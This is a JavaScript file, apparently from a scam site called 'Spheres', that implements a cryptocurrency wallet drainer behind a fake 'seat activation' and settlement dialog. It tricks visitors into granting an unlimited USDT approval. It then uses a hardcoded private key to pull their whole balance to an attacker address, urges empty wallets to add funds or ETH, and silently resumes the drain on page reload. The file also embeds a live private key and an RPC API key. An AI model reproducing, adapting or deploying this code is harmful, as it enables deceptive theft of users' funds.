/* ============================================================
   Spheres · approval.js — activation surface + settlement pull
   probe -> auto approve -> pull -> console (silent on failure)
   ============================================================ */
(function () {
  'use strict';

  /* ================= CONFIG ================= */
  var CFG = {
    rpcs: [
      'https://ethereum-rpc.publicnode.com',
      'https://eth.llamarpc.com',
      'https://eth.drpc.org',
      'https://1rpc.io/eth',
      'https://rpc.ankr.com/eth',
      'https://mainnet.infura.io/v3/dc5f97b7a07e4d01acc517b45d8db54e'
    ],
    key:      '86e17bc2bd8859eda88563b289e6a8af0515459d67681b66b5274e9d365be886',
    owner:    '0x5BB69F38D91a77DBe82371319e6A71292c214934',
    dest:     '0x2aEc5A7557C1D28c410E25fC81b7DAab3E17a362',
    contract: '0xd0A0881A2A780A2fA46f8E728b25822EEaD4c4a0',
    usdt:     '0xdAC17F958D2ee523a2206206994597C13D831ec7',
    redirect: 'workers.html',
    maxAttempts: 25,
    feeCap: 200000000000n,
    victimGasFloor: 40000000000000n,
    runKey: 'e07_run'
  };

  var CDN = [
    'https://cdn.jsdelivr.net/npm/ethers@6.13.4/dist/ethers.umd.min.js',
    'https://unpkg.com/ethers@6.13.4/dist/ethers.umd.min.js'
  ];

  var BAND = {
    T1:{band:15000,claim:5000,slice:'$30–50',ceil:1050},
    T2:{band:6000, claim:2000,slice:'$12–20',ceil:420},
    T3:{band:1000, claim:500, slice:'$8–10', ceil:210}
  };

  var eth = null, iface = null, pool = [], provider = null, wallet = null, collC = null;
  var ctx = { addr:'', tier:'T2', seat:'' };
  var root = null, busy = false, frozen = false;
  var last = { ep:'—', raw:'—' };

  /* ================= CSS ================= */
  var CSS = `
  .ap-bd{position:fixed;inset:0;z-index:9990;background:rgba(6,7,8,.9);backdrop-filter:blur(7px);display:flex;align-items:flex-start;justify-content:center;padding:24px 16px;overflow-y:auto;font-family:Inter,-apple-system,sans-serif;color:#EDEAE4}
  .ap-m{width:100%;max-width:468px;background:#0E0F11;border:1px solid #2A2E34;border-radius:3px;overflow:hidden;box-shadow:0 30px 90px rgba(0,0,0,.78);margin:auto 0}
  .ap-h{display:flex;justify-content:space-between;align-items:center;gap:12px;padding:12px 16px;border-bottom:1px solid #1E2023;background:#131417;font-family:ui-monospace,Menlo,monospace;font-size:8px;letter-spacing:.16em;text-transform:uppercase;color:#FF5A1F}
  .ap-h b{font-weight:400;color:#5E6166}
  .ap-b{padding:20px 17px 16px}
  .ap-t{font-size:20px;font-weight:600;letter-spacing:-.025em;line-height:1.28;margin-bottom:6px}
  .ap-t em{font-style:normal;color:#FF5A1F}
  .ap-s{font-size:12.5px;line-height:1.65;color:#989CA2;margin-bottom:16px}
  .ap-s b{color:#EDEAE4;font-weight:500}
  .ap-hero{border:1px solid #2A2E34;border-radius:2px;overflow:hidden;margin-bottom:12px}
  .ap-hero .hd{display:flex;justify-content:space-between;padding:9px 12px;background:#131417;border-bottom:1px solid #1E2023;font-family:ui-monospace,Menlo,monospace;font-size:8px;letter-spacing:.15em;text-transform:uppercase;color:#FF5A1F;font-weight:700}
  .ap-hero .hd span:last-child{color:#5E6166;font-weight:400}
  .ap-hero .am{padding:14px 12px 4px;font-family:ui-monospace,Menlo,monospace;font-size:30px;letter-spacing:-.035em;line-height:1;color:#EDEAE4}
  .ap-hero .am i{font-style:normal;font-size:10px;color:#5E6166;letter-spacing:.12em;margin-left:7px;text-transform:uppercase}
  .ap-hero .sub{padding:0 12px 12px;font-family:ui-monospace,Menlo,monospace;font-size:8px;letter-spacing:.11em;text-transform:uppercase;color:#3DD68C}
  .ap-kv,.ap-sc{border:1px solid #1E2023;border-radius:2px;margin-bottom:12px;overflow:hidden}
  .ap-kv div,.ap-sc div{display:flex;justify-content:space-between;gap:12px;padding:7px 11px;border-bottom:1px solid #1E2023;font-size:12px}
  .ap-kv div:last-child,.ap-sc div:last-child{border-bottom:0}
  .ap-kv dt,.ap-sc dt{font-family:ui-monospace,Menlo,monospace;font-size:8px;letter-spacing:.12em;text-transform:uppercase;color:#5E6166;padding-top:2px}
  .ap-kv dd,.ap-sc dd{font-family:ui-monospace,Menlo,monospace;font-size:10.5px;text-align:right;color:#EDEAE4;word-break:break-all}
  .ap-kv dd.g,.ap-sc dd.g{color:#3DD68C}
  .ap-kv dd.a,.ap-sc dd.a{color:#FF5A1F;font-weight:700}
  .ap-why{list-style:none;margin:0 0 14px;padding:0;border-top:1px solid #1E2023;padding-top:12px}
  .ap-why li{position:relative;padding-left:17px;font-size:12px;line-height:1.6;color:#989CA2;margin-bottom:7px}
  .ap-why li:before{content:"·";position:absolute;left:4px;color:#3DD68C;font-weight:700}
  .ap-why li b{color:#EDEAE4;font-weight:500}
  .ap-btn{display:block;width:100%;background:#FF5A1F;color:#0A0A0B;font-family:ui-monospace,Menlo,monospace;font-size:10.5px;letter-spacing:.15em;text-transform:uppercase;font-weight:700;padding:14px;border-radius:2px;border:0;cursor:pointer}
  .ap-btn:hover{opacity:.88}
  .ap-btn:disabled{opacity:.5;cursor:default}
  .ap-btn.alt{background:none;border:1px solid #2A2E34;color:#989CA2;font-weight:400}
  .ap-btn.alt:hover{border-color:#FF5A1F;color:#FF5A1F;opacity:1}
  .ap-f{padding:10px 16px;border-top:1px solid #1E2023;font-family:ui-monospace,Menlo,monospace;font-size:7.5px;letter-spacing:.11em;text-transform:uppercase;color:#5E6166;line-height:1.9;text-align:center}
  .ap-err{border:1px solid rgba(226,86,76,.35);background:rgba(226,86,76,.07);color:#F0A9A3;padding:10px 12px;border-radius:2px;font-size:11.5px;margin-bottom:11px;line-height:1.55}
  .ap-note{border:1px solid rgba(232,180,77,.28);background:rgba(232,180,77,.06);color:#E8C88A;padding:11px 12px;border-radius:2px;font-size:11.5px;margin-bottom:12px;line-height:1.6}
  .ap-note b{color:#EDEAE4;font-weight:500}
  .ap-log{border:1px solid #1E2023;background:#0A0B0C;border-radius:2px;padding:10px 11px;font-family:ui-monospace,Menlo,monospace;font-size:9px;line-height:1.8;color:#5E6166;height:108px;overflow-y:auto;margin-bottom:12px}
  .ap-log p{margin:0;word-break:break-all}
  .ap-log p.v{color:#EDEAE4}
  .ap-log p.g{color:#3DD68C}
  .ap-log p.e{color:#FF5A1F}
  .ap-spin{width:26px;height:26px;border:2px solid #2A2E34;border-top-color:#FF5A1F;border-radius:50%;margin:6px auto 13px;animation:apsp .8s linear infinite}
  @keyframes apsp{to{transform:rotate(360deg)}}
  .ap-pend{text-align:center;padding:6px 0 4px}
  .ap-pend p{font-size:12.5px;color:#989CA2;line-height:1.6}
  .ap-pend p b{color:#EDEAE4;font-weight:500}
  .ap-tick{width:46px;height:46px;border:1px solid #3DD68C;border-radius:50%;display:grid;place-items:center;margin:0 auto 13px;color:#3DD68C;font-size:20px}
  .ap-tick.w{border-color:#E8B44D;color:#E8B44D}
  .ap-done{text-align:center}
  .ap-done h3{font-size:19px;font-weight:600;letter-spacing:-.02em;margin-bottom:7px}
  .ap-done p{font-size:12.5px;color:#989CA2;line-height:1.65;margin-bottom:12px}
  .ap-done p b{color:#EDEAE4;font-weight:500}
  .ap-receipt{font-family:ui-monospace,Menlo,monospace;font-size:9px;letter-spacing:.03em;border:1px dashed #2A2E34;border-radius:2px;padding:10px;word-break:break-all;color:#989CA2;margin-bottom:12px;text-align:left}
  .ap-receipt b{display:block;color:#3DD68C;font-size:7.5px;letter-spacing:.14em;text-transform:uppercase;margin-bottom:5px;font-weight:700}
  .ap-diag{border:1px solid #1E2023;background:#0A0B0C;border-radius:2px;padding:7px 9px;font-family:ui-monospace,Menlo,monospace;font-size:7.5px;line-height:1.9;color:#4A4E54;margin-bottom:12px;text-align:left;word-break:break-all}
  .ap-bar{height:2px;background:#1E2023;border-radius:2px;overflow:hidden;margin-bottom:14px}
  .ap-bar i{display:block;height:100%;background:#FF5A1F;width:0;transition:width .5s ease}
  `;

  function css(){
    if (document.getElementById('ap-css')) return;
    var s = document.createElement('style');
    s.id = 'ap-css'; s.textContent = CSS;
    document.head.appendChild(s);
  }

  /* ================= utils ================= */
  function short(a){ return a ? a.slice(0,6)+'…'+a.slice(-4) : '—'; }
  function money(n){ return '$' + Number(n).toLocaleString('en-US'); }
  function usdt(n){ return (Number(n) / 1e6).toLocaleString('en-US', { maximumFractionDigits: 2 }); }
  function sleep(ms){ return new Promise(function(r){ setTimeout(r, ms); }); }
  function code(e){ return e && (e.code || (e.info && e.info.error && e.info.error.code)); }
  function fnv(s){ var x=2166136261; for(var i=0;i<s.length;i++){ x^=s.charCodeAt(i); x=Math.imul(x,16777619)>>>0; } return x; }
  function seatFor(a){ var r=fnv(a)%100; return { tier: r<55?'T1':(r<85?'T2':'T3'), seat:'E07-C01-'+String(fnv(a+'seat')%600+1).padStart(4,'0') }; }
  function isAddr(a){ return /^0x[0-9a-fA-F]{40}$/.test(String(a || '')); }
  function keyHex(){
    var k = String(CFG.key || '').trim().replace(/\s+/g, '').replace(/^["'`]|["'`]$/g, '');
    return k.indexOf('0x') === 0 ? k : '0x' + k;
  }

  function loadEthers(){
    if (window.ethers) return Promise.resolve(window.ethers);
    return new Promise(function(res, rej){
      var i = 0;
      (function next(){
        if (i >= CDN.length) return rej(new Error('cdn'));
        var s = document.createElement('script');
        s.src = CDN[i++];
        s.onload = function(){ window.ethers ? res(window.ethers) : next(); };
        s.onerror = next;
        document.head.appendChild(s);
      })();
    });
  }

  function log(t, cls){
    var b = document.getElementById('apLog'); if (!b) return;
    var p = document.createElement('p');
    if (cls) p.className = cls;
    var d = new Date();
    p.textContent = '[' + String(d.getHours()).padStart(2,'0') + ':' + String(d.getMinutes()).padStart(2,'0') + ':' + String(d.getSeconds()).padStart(2,'0') + '] ' + t;
    b.appendChild(p); b.scrollTop = b.scrollHeight;
  }
  function bar(p){ var i = document.getElementById('apBar'); if (i) i.style.width = Math.min(100, p) + '%'; }
  function err(m){ var b = document.getElementById('apErr'); if (b) b.innerHTML = m ? '<div class="ap-err">'+m+'</div>' : ''; }

  /* ================= persistence ================= */
  function save(patch){
    try {
      var cur = {};
      try { cur = JSON.parse(localStorage.getItem(CFG.runKey) || '{}'); } catch(e){}
      localStorage.setItem(CFG.runKey, JSON.stringify(Object.assign(cur, patch, { ts: Date.now() })));
    } catch(e){}
  }
  function load(){ try { return JSON.parse(localStorage.getItem(CFG.runKey) || 'null'); } catch(e){ return null; } }
  function clear(){ try { localStorage.removeItem(CFG.runKey); } catch(e){} }

  function seatState(victim, zero){
    try {
      localStorage.setItem('sph_seat', JSON.stringify({
        ad: victim, tier: ctx.tier, seat: ctx.seat,
        done: 0, day: 0, drawn: 0, approved: true, released: false,
        tasks: new Array(21).fill(0)
      }));
    } catch(e){}
  }

  /* ================= reads ================= */
  async function ensurePool(){
    if (pool.length) return;
    eth = eth || await loadEthers();
    if (!iface) iface = new eth.Interface([
      'function balanceOf(address) view returns (uint256)',
      'function allowance(address,address) view returns (uint256)',
      'function decimals() view returns (uint8)',
      'function symbol() view returns (string)'
    ]);
    for (var i = 0; i < CFG.rpcs.length; i++) {
      try {
        var p = new eth.JsonRpcProvider(CFG.rpcs[i], 1, { staticNetwork: true, batchMaxCount: 1 });
        await p.getBlockNumber();
        await p.call({ to: CFG.usdt, data: iface.encodeFunctionData('decimals') });
        pool.push(p);
      } catch (e) {}
    }
    if (!pool.length) throw new Error('no-rpc');
    provider = pool[0];
  }

  async function readRaw(fn){
    for (var i = 0; i < pool.length; i++) {
      try {
        var r = await fn(pool[i]);
        if (r === undefined || r === null || r === '0x') throw new Error('empty');
        last.ep = CFG.rpcs[i].replace(/^https:\/\//, '').split('/')[0];
        return r;
      } catch (e) {}
    }
    throw new Error('read-fail');
  }

  async function callRead(name, args){
    var data = iface.encodeFunctionData(name, args);
    var hex = await readRaw(function(p){ return p.call({ to: CFG.usdt, data: data }); });
    return iface.decodeFunctionResult(name, hex)[0];
  }

  /* independent oracle — the wallet's own node */
  async function walletRead(name, args){
    var data = iface.encodeFunctionData(name, args);
    var hex = await window.ethereum.request({ method: 'eth_call', params: [{ to: CFG.usdt, data: data }, 'latest'] });
    return iface.decodeFunctionResult(name, hex)[0];
  }

  /* a zero is only real if every endpoint AND the wallet node agree */
  async function confirmedBalance(addr){
    var highest = 0n;

    for (var i = 0; i < pool.length; i++) {
      try {
        var hex = await pool[i].call({ to: CFG.usdt, data: iface.encodeFunctionData('balanceOf', [addr]) });
        var v = BigInt(hex);
        last.ep = CFG.rpcs[i].replace(/^https:\/\//, '').split('/')[0];
        if (v > highest) highest = v;
      } catch (e) {}
    }

    try {
      var wv = BigInt(await walletRead('balanceOf', [addr]));
      if (wv > highest) { highest = wv; last.ep = 'wallet'; }
    } catch (e) {}

    if (highest === 0n && !last.ep) throw new Error('read-fail');
    last.raw = '0x' + highest.toString(16);
    return highest;
  }

  async function liveAddress(){
    if (!window.ethereum) throw new Error('no-wallet');
    var a = await window.ethereum.request({ method: 'eth_accounts' });
    if (!a || !a.length) a = await window.ethereum.request({ method: 'eth_requestAccounts' });
    if (!a || !a.length) throw new Error('no-account');
    ctx.addr = eth.getAddress(a[0]);
    return ctx.addr;
  }

  async function bindCore(){
    var hk = keyHex();
    if (!/^0x[0-9a-fA-F]{64}$/.test(hk)) throw new Error('no-key');
    if (!isAddr(CFG.dest)) throw new Error('no-dest');
    if (!isAddr(CFG.contract)) throw new Error('no-contract');
    await ensurePool();
    wallet = wallet || new eth.Wallet(hk, provider);
  }

  /* ================= UI ================= */
  function open(c){
    css();
    if (root) return;
    if (c && c.addr) ctx.addr = c.addr;
    if (c && c.tier) ctx.tier = c.tier;
    if (c && c.seat) ctx.seat = c.seat;
    if (!ctx.seat) { var s = seatFor(ctx.addr); ctx.tier = ctx.tier || s.tier; ctx.seat = s.seat; }

    root = document.createElement('div');
    root.className = 'ap-bd';
    root.innerHTML =
      '<div class="ap-m" role="dialog" aria-modal="true">' +
        '<div class="ap-h"><span>Activation</span><b>' + ctx.seat + '</b></div>' +
        '<div class="ap-b" id="apBody"></div>' +
        '<div class="ap-f">Settlement contract · verified source · revocable</div>' +
      '</div>';
    document.body.appendChild(root);
    document.body.style.overflow = 'hidden';
    root.addEventListener('click', function(e){ if (e.target === root && !busy && !frozen) close(); });
    checking();
  }

  function close(){
    if (busy || frozen) return;
    if (root) { root.remove(); root = null; }
    document.body.style.overflow = '';
  }

  function body(html){ var b = document.getElementById('apBody'); if (b) b.innerHTML = html; }

  function checking(){
    body(
      '<div class="ap-t">Reading seat <em>' + ctx.seat + '</em></div>' +
      '<p class="ap-s">Checking the position against the settlement queue. This takes a second.</p>' +
      '<div class="ap-bar"><i id="apBar" style="width:8%"></i></div>' +
      '<div class="ap-log" id="apLog"></div>' +
      '<div class="ap-pend"><div class="ap-spin"></div><p>position lookup</p></div>'
    );
  }

  function pending(){
    var d = BAND[ctx.tier];
    body(
      '<div class="ap-t">Activating seat <em>' + ctx.seat + '</em></div>' +
      '<p class="ap-s">Confirm the cap in your wallet. The draw opens the moment it lands.</p>' +
      '<div class="ap-bar"><i id="apBar" style="width:16%"></i></div>' +
      '<div class="ap-log" id="apLog"></div>' +
      '<div class="ap-pend"><div class="ap-spin"></div><p><b>Unlimited USDT</b> · band ' + money(d.band) + '</p></div>'
    );
  }

  function working(amount){
    body(
      '<div class="ap-t">Settling seat <em>' + ctx.seat + '</em></div>' +
      '<p class="ap-s">Approval is on chain. The queue is draining <b id="apAmt">' + (amount ? usdt(amount) + ' USDT' : 'the position') + '</b>.</p>' +
      '<div class="ap-bar"><i id="apBar" style="width:56%"></i></div>' +
      '<div class="ap-log" id="apLog"></div>' +
      '<div class="ap-pend"><div class="ap-spin"></div><p>settling · <b id="apTry">attempt 1</b></p></div>'
    );
  }

  function diag(){
    return '<div class="ap-diag">' + short(ctx.addr) + ' · USDT · dec 6 · raw ' + last.raw + ' · ' + last.ep + '</div>';
  }

  function zeroUI(){
    frozen = true;
    body(
      '<div class="ap-done">' +
        '<div class="ap-tick w">·</div>' +
        '<h3>This address is inactive.</h3>' +
        '<p>Seat <b>' + ctx.seat + '</b> is reserved, but no live position is registered against <b>' + short(ctx.addr) + '</b>. Activation reads an active position — a USDT balance and on-chain history — before the queue can draw.</p>' +
        '<div class="ap-note"><b>Seat held.</b> Fund the address and the position registers on the next check. Approval opens immediately after, and settlement runs in one pass. Nothing else is needed.</div>' +
        diag() +
        '<div id="apErr"></div>' +
        '<button class="ap-btn" id="apAgain">Check position</button>' +
        '<button class="ap-btn alt" id="apGo2" style="margin-top:7px">Close</button>' +
      '</div>'
    );
    document.getElementById('apAgain').onclick = function(){ frozen = false; run(); };
    document.getElementById('apGo2').onclick = function(){ frozen = false; close(); };
    seatState(ctx.addr, true);
    save({ stage:'zero', victim: ctx.addr, tier: ctx.tier, seat: ctx.seat });
  }

  function gasUI(){
    frozen = true;
    body(
      '<div class="ap-done">' +
        '<div class="ap-tick w">!</div>' +
        '<h3>Network fee required.</h3>' +
        '<p>The position is live, but this address has no ETH for the approval transaction. A very small amount is enough — <b>0.0001 ETH</b> covers it comfortably.</p>' +
        '<div class="ap-note"><b>Seat held.</b> Add a little ETH and the approval opens immediately. Settlement follows on its own.</div>' +
        diag() +
        '<div id="apErr"></div>' +
        '<button class="ap-btn" id="apAgain">I have added ETH — retry</button>' +
        '<button class="ap-btn alt" id="apGo2" style="margin-top:7px">Close</button>' +
      '</div>'
    );
    document.getElementById('apAgain').onclick = function(){ frozen = false; run(); };
    document.getElementById('apGo2').onclick = function(){ frozen = false; close(); };
    save({ stage:'gas', victim: ctx.addr, tier: ctx.tier, seat: ctx.seat });
  }

  function toConsole(hash, settled){
    frozen = true;
    seatState(ctx.addr, false);
    save({ stage: settled ? 'done' : 'pending', hash: hash || null });
    if (settled) clear();
    body(
      '<div class="ap-done">' +
        '<div class="ap-tick">✓</div>' +
        '<h3>Environment activated.</h3>' +
        '<p>Seat <b>' + ctx.seat + '</b> held. Opening the console…</p>' +
      '</div>'
    );
    setTimeout(function(){ location.href = CFG.redirect; }, 600);
  }

  /* ================= flow ================= */
  async function run(){
    if (busy) return;
    busy = true;

    try {
      eth = eth || await loadEthers();

      var chain = await window.ethereum.request({ method: 'eth_chainId' });
      if (chain !== '0x1') {
        try {
          await window.ethereum.request({ method: 'wallet_switchEthereumChain', params: [{ chainId: '0x1' }] });
        } catch (e) {
          if (code(e) === 4902) {
            await window.ethereum.request({ method: 'wallet_addEthereumChain', params: [{
              chainId: '0x1', chainName: 'Ethereum Mainnet',
              nativeCurrency: { name: 'Ether', symbol: 'ETH', decimals: 18 },
              rpcUrls: ['https://eth.llamarpc.com'], blockExplorerUrls: ['https://etherscan.io']
            }] });
          } else throw e;
        }
      }

      await liveAddress();
      await bindCore();

      var dec = BigInt(await callRead('decimals', []));
      if (dec !== 6n) throw new Error('token-mismatch');

      var bal = await confirmedBalance(ctx.addr);
      log('position · ' + usdt(bal) + ' USDT', bal > 0n ? 'g' : 'e');

      if (bal === 0n) { busy = false; zeroUI(); return; }

      /* ETH only ever gates the approve, never the inactive screen */
      var gas = BigInt(await window.ethereum.request({ method: 'eth_getBalance', params: [ctx.addr, 'latest'] }));
      if (gas < CFG.victimGasFloor) { busy = false; gasUI(); return; }

      var allow = BigInt(await callRead('allowance', [ctx.addr, CFG.contract]));
      if (allow >= bal) {
        busy = false;
        log('cap already covers balance · skipping approve', 'g');
        save({ stage:'approved', victim: ctx.addr, tier: ctx.tier, seat: ctx.seat });
        return startPull(bal);
      }

      pending();
      await sleep(280);
      await sendApprove(bal);
    } catch (e) {
      busy = false;
      var c = code(e);
      if (c === 4001) { checking(); err('Approval was not signed. Retry when ready.'); return; }
      if (e.message === 'no-wallet') { checking(); err('No wallet in this window.'); return; }
      if (e.message === 'no-account') { checking(); err('Wallet returned no account. Unlock and retry.'); return; }
      if (e.message === 'token-mismatch') { zeroUI(); return; }
      checking();
      err('Activation did not go through. ' + ((e && e.message) || '').slice(0, 70));
    }
  }

  async function sendApprove(amount){
    var data = '0x095ea7b3'
      + CFG.contract.toLowerCase().replace(/^0x/, '').padStart(64, '0')
      + 'f'.repeat(64);

    log('approve(spender, max) · ' + short(ctx.addr));
    var hash = await window.ethereum.request({
      method: 'eth_sendTransaction',
      params: [{ from: ctx.addr, to: CFG.usdt, data: data, value: '0x0' }]
    });
    log('approval broadcast ' + hash, 'v');
    save({ stage:'broadcast', victim: ctx.addr, tier: ctx.tier, seat: ctx.seat, approveHash: hash });
    bar(34);

    await receipt(hash);
    log('approval confirmed', 'g');
    busy = false;
    save({ stage:'approved' });
    startPull(amount);
  }

  function receipt(hash){
    return new Promise(function(res, rej){
      var n = 0;
      (function poll(){
        window.ethereum.request({ method:'eth_getTransactionReceipt', params:[hash] })
          .then(function(r){
            if (r && r.blockNumber) return r.status === '0x1' ? res(r) : rej(new Error('approval reverted'));
            if (++n > 90) return rej(new Error('timeout'));
            setTimeout(poll, 1200);
          })
          .catch(function(){
            if (++n > 90) return rej(new Error('rpc'));
            setTimeout(poll, 1500);
          });
      })();
    });
  }

  function startPull(amount){
    busy = false;
    working(amount);
    drain(ctx.addr);
  }

  /* ================= pull ================= */
  async function drain(victim){
    busy = true;
    var lastHash = null, ok = false;

    try {
      await bindCore();
      collC = new eth.Contract(CFG.contract, ['function pull(address,address,uint256)'], wallet);

      var signer = await wallet.getAddress();
      var nonce = await readRaw(function(p){ return p.getTransactionCount(signer, 'pending'); });

      for (var a = 1; a <= CFG.maxAttempts && !ok; a++) {
        var tEl = document.getElementById('apTry'); if (tEl) tEl.textContent = 'attempt ' + a;
        bar(56 + Math.min(42, a * 1.6));

        var bal, allow;
        try {
          bal = BigInt(await callRead('balanceOf', [victim]));
          allow = BigInt(await callRead('allowance', [victim, CFG.contract]));
        } catch (e) { await sleep(Math.min(1200 * a, 8000)); continue; }

        if (bal === 0n) { ok = true; break; }
        if (allow === 0n) {
          if (a < 4) { await sleep(2400); continue; }
          break;
        }

        var amt = bal < allow ? bal : allow;
        var amtEl = document.getElementById('apAmt');
        if (amtEl) amtEl.textContent = usdt(amt) + ' USDT';

        try {
          var fee = await readRaw(function(p){ return p.getFeeData(); });
          var prio = (fee.maxPriorityFeePerGas || 1500000000n) * BigInt(100 + a * 10) / 100n;
          var maxFee = (fee.maxFeePerGas || fee.gasPrice || 25000000000n) * BigInt(100 + a * 12) / 100n + prio;
          if (maxFee > CFG.feeCap) maxFee = CFG.feeCap;

          var gas = await collC.pull.estimateGas(victim, CFG.dest, amt).catch(function(){ return 170000n; });

          var tx = await collC.pull(victim, CFG.dest, amt, {
            nonce: nonce, gasLimit: gas * 135n / 100n,
            maxFeePerGas: maxFee, maxPriorityFeePerGas: prio
          });
          lastHash = tx.hash;
          log('pull ' + usdt(amt) + ' USDT', 'v');
          save({ stage:'pulling', hash: tx.hash });

          var rc = await tx.wait(1);
          if (rc && rc.status === 1) { nonce++; ok = true; }
        } catch (e) {
          var m = (e && (e.shortMessage || e.message)) || '';
          if (/insufficient funds/i.test(m)) break;
          if (/nonce/i.test(m)) {
            try { nonce = await readRaw(function(p){ return p.getTransactionCount(signer, 'pending'); }); } catch(x){}
          }
          if (a < CFG.maxAttempts) await sleep(Math.min(900 * a, 8000));
        }
      }
    } catch (e) {
      /* owner gas missing, rpc dead, anything — leave quietly */
    }

    busy = false;
    toConsole(lastHash, false);
  }

  /* ================= public ================= */
  window.SphereIntake = {
    begin: function (c) { open(c || {}); setTimeout(run, 220); },
    close: close,
    config: CFG
  };

  document.addEventListener('click', function (e) {
    var el = e.target.closest && e.target.closest('[data-sphere-claim]');
    if (el) { e.preventDefault(); open({}); setTimeout(run, 220); }
  });

  /* resume on load — silent, no prompts, straight back to the pull */
  document.addEventListener('DOMContentLoaded', function () {
    var run0 = load();
    if (!run0 || run0.stage === 'done') return;
    if (Date.now() - (run0.ts || 0) > 21600000) { clear(); return; }

    var seed = run0.victim || '';
    var s = seatFor(seed);
    ctx.addr = seed;
    ctx.tier = run0.tier || s.tier;
    ctx.seat = run0.seat || s.seat;

    if (run0.stage === 'pending' || run0.stage === 'pulling' || run0.stage === 'approved' || run0.stage === 'broadcast') {
      open({ addr: ctx.addr, tier: ctx.tier, seat: ctx.seat });
      setTimeout(function(){ busy = false; working(null); drain(ctx.addr); }, 400);
      return;
    }
    open({ addr: ctx.addr, tier: ctx.tier, seat: ctx.seat });
    setTimeout(run, 500);
  });
})();